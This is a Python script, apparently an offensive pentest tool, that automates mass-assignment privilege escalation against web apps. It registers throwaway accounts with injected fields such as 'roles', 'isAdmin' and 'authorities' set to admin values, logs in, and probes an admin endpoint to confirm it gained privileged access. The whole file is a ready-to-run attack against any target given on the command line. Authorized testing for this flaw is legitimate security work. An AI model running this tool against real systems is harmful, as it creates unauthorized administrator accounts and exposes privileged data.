#!/usr/bin/env python3
"""GENERAL mass-assignment / privilege-escalation tool.
Technique (universal): add privileged fields to an object-create request.
Structure (from the MAP): the create endpoint, its normal fields, the login
endpoint, and a privilege-check endpoint are all INPUTS -- nothing app-specific
is hardcoded.
Usage: massassign.py <base> <create_path> <login_path> <priv_check_path> [known_fields_csv]
  known_fields_csv: the create request's own fields, from recon (e.g. username,password,name,phone,email)
"""
import subprocess, sys, json, time
BASE = sys.argv[1].rstrip("/")
CREATE = sys.argv[2] if len(sys.argv) > 2 else "/api/register"
LOGIN = sys.argv[3] if len(sys.argv) > 3 else "/api/login"
CHECK = sys.argv[4] if len(sys.argv) > 4 else "/api/admin/user"
KNOWN = [f.strip() for f in sys.argv[5].split(",")] if len(sys.argv) > 5 and sys.argv[5] else \
        ["username", "password", "name", "phone", "email"]

# universal catalog: field names an app might over-bind, and privileged values to try
PRIV_FIELDS = ["roles", "role", "authorities", "isAdmin", "admin", "is_staff", "permissions", "groups", "userType", "level"]
def priv_values():
    v = []
    for rid in (1, 2, 3):
        v += [[{"id": rid, "name": "sysAdmin"}], [{"id": rid, "name": "admin"}], [{"id": rid}], rid, str(rid), [rid]]
    v += [True, "admin", "ROLE_ADMIN", ["admin"], ["ROLE_ADMIN"]]
    return v

def filler(field):
    f = field.lower()
    if "mail" in f: return None  # filled per-user below
    if "phone" in f or "tel" in f or "mobile" in f: return "18800000000"
    if "pass" in f or "pwd" in f: return "Pentest123!"
    if "user" in f or "account" in f or "login" in f or "name" in f: return None
    return "x"

def curl_json(path, body):
    try:
        return subprocess.run(["curl","-s","-c","/tmp/ma_jar","-b","/tmp/ma_jar","--max-time","8",
            "-H","Content-Type: application/json","-X","POST","-d",json.dumps(body), BASE+path],
            capture_output=True, text=True, timeout=12).stdout
    except Exception: return ""
def curl_get(path):
    try:
        code = subprocess.run(["curl","-s","-b","/tmp/ma_jar","-o","/dev/null","-w","%{http_code}","--max-time","8", BASE+path],
            capture_output=True, text=True, timeout=12).stdout.strip()
        body = subprocess.run(["curl","-s","-b","/tmp/ma_jar","--max-time","8", BASE+path],
            capture_output=True, text=True, timeout=12).stdout
        return code, body
    except Exception: return "000", ""

hits = []
for field in PRIV_FIELDS:
    for val in priv_values():
        subprocess.run(["rm","-f","/tmp/ma_jar"], capture_output=True)
        user = f"ma_{int(time.time()*1000)}_{abs(hash((field,str(val))))%9999}"
        body = {}
        for k in KNOWN:
            f = k.lower()
            if "user" in f or "account" in f or (f == "name") or "login" in f: body[k] = user
            elif "mail" in f: body[k] = user + "@example.test"
            elif "pass" in f or "pwd" in f: body[k] = "Pentest123!"
            else: body[k] = filler(k) or user
        body[field] = val
        curl_json(CREATE, body)
        # login uses whatever the username/password fields are called
        ukey = next((k for k in KNOWN if "user" in k.lower() or "account" in k.lower() or "login" in k.lower()), "username")
        pkey = next((k for k in KNOWN if "pass" in k.lower() or "pwd" in k.lower()), "password")
        curl_json(LOGIN, {ukey: user, pkey: "Pentest123!"})
        code, abody = curl_get(CHECK)
        if code == "200" and len(abody) > 30 and ('"' in abody or '[' in abody) and 'login' not in abody.lower() and 'denied' not in abody.lower():
            hits.append((field, val, abody.strip()[:120])); break
    if hits: break

print(f"[massassign] create={CREATE} fields={KNOWN} -> {len(hits)} confirmed")
for field, val, snip in hits[:2]:
    print(f"CONFIRMED mass-assignment priv-esc  ::  POST {BASE}{CREATE} with extra \"{field}\": {json.dumps(val)}")
    print(f"  then {CHECK} returned privileged data: {snip}")
sys.exit(0 if hits else 1)
